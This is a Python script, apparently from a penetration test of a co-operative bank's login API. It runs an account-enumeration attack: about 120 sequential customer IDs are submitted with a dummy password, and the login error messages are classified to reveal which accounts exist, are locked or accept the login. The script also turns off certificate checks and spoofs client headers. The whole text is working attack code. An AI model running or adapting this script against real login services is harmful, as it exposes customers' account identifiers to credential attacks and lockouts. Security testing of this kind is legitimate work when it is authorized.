#!/usr/bin/env python3
"""
Account Enumeration via Login Error Message Differentiation
Authorized Security Assessment - Vulnerable Co-Operative Urban Bank Ltd
"""
import requests
import time
import urllib3
from datetime import datetime

urllib3.disable_warnings()

BASE = "https://bcbf.vulnerable.bank.in/bcbf_app/bc/login"
HEADERS = {
    "Content-Type": "application/x-www-form-urlencoded",
    "X-Real-IP": "0.0.0.0",
    "X-channel": "M",
    "X-Mobile-Version": "1000",
    "X-Mobile-Platform": "android"
}

RANGES = [
    range(1, 21),
    range(100, 121),
    range(1000, 1021),
    range(10000, 10021),
    range(100000, 100021),
    range(1000000, 1000021),
]

results = []
print(f"[*] Account Enumeration - Started {datetime.now().isoformat()}")
print(f"[*] Target: {BASE}")
print(f"[*] Testing {sum(len(r) for r in RANGES)} customer IDs\n")

for r in RANGES:
    print(f"--- Range {r.start}-{r.stop-1} ---")
    for cid in r:
        data = {
            "customerId": str(cid),
            "password": "test",
            "isEncrypted": "0",
            "channel": "M",
            "customerIdEncy": "NA",
            "deviceXMLData": ""
        }
        try:
            resp = requests.post(BASE, headers=HEADERS, data=data, verify=False, timeout=15)
            j = resp.json()
            msg = j.get("response_message", "")
            code = j.get("response_code", "")

            category = "UNKNOWN"
            if "valid customer" in msg.lower():
                category = "INVALID_FORMAT"
            elif "not register" in msg.lower():
                category = "VALID_FORMAT_NOT_REGISTERED"
            elif "invalid" in msg.lower() and "credential" in msg.lower():
                category = "VALID_ACCOUNT_WRONG_PASSWORD"
            elif "lock" in msg.lower() or "block" in msg.lower():
                category = "ACCOUNT_LOCKED"
            elif code == 1:
                category = "LOGIN_SUCCESS"
            else:
                category = f"OTHER({msg[:60]})"

            marker = ""
            if category not in ["INVALID_FORMAT", "VALID_FORMAT_NOT_REGISTERED"]:
                marker = " *** INTERESTING ***"

            entry = f"  ID={cid}: code={code}, msg=\"{msg}\", cat={category}{marker}"
            results.append(entry)
            print(entry)

        except Exception as e:
            entry = f"  ID={cid}: ERROR={str(e)[:60]}"
            results.append(entry)
            print(entry)

        time.sleep(0.3)

# Save results
output_path = "evidence/23_account_enumeration.txt"
with open(output_path, 'w') as f:
    f.write("=" * 70 + "\n")
    f.write("EVIDENCE #23 - ACCOUNT ENUMERATION VIA LOGIN ERROR DIFFERENTIATION\n")
    f.write("=" * 70 + "\n")
    f.write(f"Date: {datetime.now().isoformat()}\n")
    f.write(f"Target: {BASE}\n")
    f.write(f"Authorization: Written permission from client\n")
    f.write(f"Total IDs tested: {len(results)}\n\n")

    categories = {}
    interesting = []
    for r in results:
        for cat in ["INVALID_FORMAT", "VALID_FORMAT_NOT_REGISTERED",
                     "VALID_ACCOUNT_WRONG_PASSWORD", "ACCOUNT_LOCKED",
                     "LOGIN_SUCCESS"]:
            if cat in r:
                categories[cat] = categories.get(cat, 0) + 1
                if cat in ["VALID_ACCOUNT_WRONG_PASSWORD", "ACCOUNT_LOCKED", "LOGIN_SUCCESS"]:
                    interesting.append(r)
                break
        else:
            if "OTHER" in r:
                categories["OTHER"] = categories.get("OTHER", 0) + 1
                interesting.append(r)

    f.write("SUMMARY:\n")
    for cat, count in sorted(categories.items()):
        f.write(f"  {cat}: {count}\n")

    if interesting:
        f.write(f"\nINTERESTING FINDINGS ({len(interesting)}):\n")
        for i in interesting:
            f.write(f"{i}\n")

    f.write(f"\nDETAILED RESULTS:\n")
    f.write("-" * 70 + "\n")
    for r in results:
        f.write(f"{r}\n")

    f.write("\n" + "=" * 70 + "\n")
    f.write("END OF EVIDENCE #23\n")
    f.write("=" * 70 + "\n")

print(f"\n[+] Results saved to: {output_path}")
print(f"[+] Summary: {categories}")
if interesting:
    print(f"\n[!] INTERESTING FINDINGS: {len(interesting)}")
    for i in interesting:
        print(f"  {i}")
